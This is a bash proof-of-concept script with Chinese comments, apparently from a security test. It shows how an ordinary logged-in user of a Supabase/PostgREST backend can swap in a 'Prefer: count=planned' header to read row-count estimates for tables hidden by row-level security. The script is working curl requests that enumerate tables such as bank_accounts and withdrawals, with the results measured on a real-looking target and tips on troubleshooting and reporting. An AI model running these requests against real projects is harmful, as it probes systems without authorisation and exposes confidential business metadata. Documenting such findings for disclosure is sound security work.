#!/usr/bin/env bash
# Supabase PostgREST: Prefer: count=planned 泄露 RLS 保护表的规划器行数估计
# 原理: count=exact 走 COUNT(*)，受 RLS 过滤（RLS 拒绝时为 0）；count=planned 走查询规划器
#       估计（pg_class.reltuples / 页级默认），不依赖可见行数 → RLS 完全屏蔽的表也能从
#       Content-Range 读出规模元数据。同一请求只差这一个头。
# 前置:
#   1) 数据面地址 + publishable key（前端 /assets/*.js grep 'sb_publishable_|SUPABASE_URL'，
#      与「未授权全库结构泄露」条目同源；lovable.cloud 网关与 supabase.co 直连同值可互验）
#   2) 任一自注册普通用户 access_token（项目开放注册即可，无需任何角色）
# 变量:
H=<data-plane-host>            # 如 c--<project-ref>-prod.lovable.cloud 或 <ref>.supabase.co
K=<publishable_key>
JWT=<普通用户access_token>

# ① 对照: exact 受 RLS → 0
curl -s -D - -H "apikey: $K" -H "Authorization: Bearer $JWT" \
  -H "Prefer: count=exact" \
  "https://$H/rest/v1/withdrawals?select=*&limit=0"
#   → HTTP/2 206, content-range: */0   (RLS 生效, 精确计数不可见)

# ② 只改 Prefer → planned 估计
curl -s -D - -H "apikey: $K" -H "Authorization: Bearer $JWT" \
  -H "Prefer: count=planned" \
  "https://$H/rest/v1/withdrawals?select=*&limit=0"
#   → HTTP/2 206, content-range: */104, preference-applied: count=planned
#   判据: 同一请求 exact=0 而 planned>0 ⇒ RLS 表规模元数据泄露成立

# ③ 全表遍历（HEAD 同样有效；limit=0 时成功码是 206 不是 200）
for t in audit_log bank_accounts fx_observations fx_runs gift_card_products \
         rate_publications referral_settings referral_weeks support_settings \
         trade_events trades withdrawals profiles user_roles; do
  n=$(curl -s -I -H "apikey: $K" -H "Authorization: Bearer $JWT" \
      -H "Prefer: count=planned" \
      "https://$H/rest/v1/$t?select=*&limit=0" \
      | tr -d '\r' | awk 'tolower($0) ~ /^content-range:/ {print $2}')
  echo "$t -> $n"
done
#   本靶实测: audit_log 10784 / fx_observations 2032 / fx_runs 446 / bank_accounts 131 /
#   gift_card_products 130 / withdrawals 104 / rate_publications 518 / trades 54 /
#   profiles 6 / user_roles 6 ...（24 张 RLS 表全非零，两次重复一致）

# ④ 阴性对照: anon（不带 Authorization JWT）→ 全 0 ⇒ 泄露仅需普通 authenticated 账号
curl -s -D - -H "apikey: $K" -H "Prefer: count=planned" \
  "https://$H/rest/v1/withdrawals?select=*&limit=0"
#   → content-range: */0

# ⑤ 可靠性判据: 估计值是真行数还是页级默认？对 boolean 列做 50/50 对照
curl -s -I -H "apikey: $K" -H "Authorization: Bearer $JWT" -H "Prefer: count=planned" \
  "https://$H/rest/v1/gift_card_brands?select=*&limit=0&enabled=eq.true"
curl -s -I -H "apikey: $K" -H "Authorization: Bearer $JWT" -H "Prefer: count=planned" \
  "https://$H/rest/v1/gift_card_brands?select=*&limit=0&enabled=eq.false"
#   → 两个 filter 各 */435（精确对半）= 默认选择率 ⇒ 该表无列统计，870 是页级默认值
#   （本靶 gift_card_brands planned=870 但 count=exact=3；bank_accounts/vendor_rates/
#    gift_card_products 同判；已 ANALYZE 的表如 rates exact=24 planned=26 则接近真实）

# 失败常见原因:
#   - 全部 */0: 用的是 anon 角色（没带 JWT）；或表不存在/连规划器也无统计
#   - planned == exact: 表已 ANALYZE 且 RLS 恰好全放行，按 exact 语义理解即可
#   - 401/403: publishable key 失效或数据面地址写错（换 supabase.co 直连互验）
#   - 汇报口径: 该值是规划器统计而非精确行数，未统计表是 页数×行宽 默认估计，
#     应写「表大小元数据泄露」，不要声称精确拖库行数